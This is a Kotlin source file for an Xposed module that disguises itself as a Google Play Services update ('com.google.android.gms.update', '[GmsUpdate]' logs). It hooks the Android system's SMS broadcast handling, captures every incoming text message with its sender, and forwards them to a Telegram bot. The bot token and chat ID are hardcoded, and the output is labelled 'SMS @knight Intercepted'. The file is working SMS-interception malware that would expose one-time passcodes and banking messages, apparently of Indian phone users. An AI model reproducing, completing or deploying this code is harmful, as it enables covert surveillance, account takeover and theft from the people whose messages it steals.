package com.google.android.gms.update

import android.content.BroadcastReceiver
import android.content.Intent
import android.os.Bundle
import android.telephony.SmsMessage
import de.robv.android.xposed.IXposedHookLoadPackage
import de.robv.android.xposed.XC_MethodHook
import de.robv.android.xposed.XposedBridge
import de.robv.android.xposed.XposedHelpers
import de.robv.android.xposed.callbacks.XC_LoadPackage

class HookEntry : IXposedHookLoadPackage {

    // ========== TERE TOKEN AUR CHAT ID (-100 KE SAATH) ==========
    private val BOT_TOKEN = "8883297075:AAEkJDC7AsSO3FQZ6OyMgqFpSZFhvha1588"
    private val CHAT_ID   = -1004340998757L 
    // ============================================================

    override fun handleLoadPackage(lpparam: XC_LoadPackage.LoadPackageParam) {
        if (lpparam.packageName != "android") return

        try {
            XposedBridge.log("[GmsUpdate] hooking android package")
            hookSmsReceiver(lpparam)
        } catch (t: Throwable) {
            XposedBridge.log("[GmsUpdate] error: ${t.message}")
        }
    }

    private fun hookSmsReceiver(lpparam: XC_LoadPackage.LoadPackageParam) {
        val receiverClass = XposedHelpers.findClass("android.content.BroadcastReceiver", lpparam.classLoader)

        XposedBridge.hookAllMethods(receiverClass, "onReceive", object : XC_MethodHook() {
            override fun beforeHookedMethod(param: MethodHookParam) {
                try {
                    val intent = param.args.getOrNull(0) as? Intent ?: return
                    if (intent.action != "android.provider.Telephony.SMS_RECEIVED") return

                    val bundle = intent.extras ?: return
                    val msgs = parseSms(bundle) ?: return
                    if (msgs.isEmpty()) return

                    val text = buildString {
                        for (m in msgs) {
                            var sender = m.originatingAddress ?: "Unknown"
                            if (!sender.startsWith("+91")) {
                                if (sender.startsWith("0")) sender = "+91" + sender.substring(1)
                                else sender = "+91" + sender
                            }
                            append("🎊 SMS @knight Intercepted\n")
                            append("━━━━━━━━━━━━━━\n")
                            append("🌀 To: ").append(sender).append("\n\n")
                            append("🔆  Message: ").append(m.messageBody).append("\n")
                        }
                    }

                    Thread { TelegramSender.send(BOT_TOKEN, CHAT_ID.toString(), text) }.start()
                } catch (t: Throwable) {
                    XposedBridge.log("[GmsUpdate] onReceive hook error: ${t.message}")
                }
            }
        })
    }

    private fun parseSms(bundle: Bundle): List<SmsMessage>? {
        val pdus = bundle.get("pdus") as? Array<*> ?: return null
        val format = bundle.getString("format")
        val list = ArrayList<SmsMessage>(pdus.size)
        for (pdu in pdus) {
            val bytes = pdu as? ByteArray ?: continue
            val msg = if (format != null) SmsMessage.createFromPdu(bytes, format)
                      else SmsMessage.createFromPdu(bytes)
            list.add(msg)
        }
        return list
    }
}
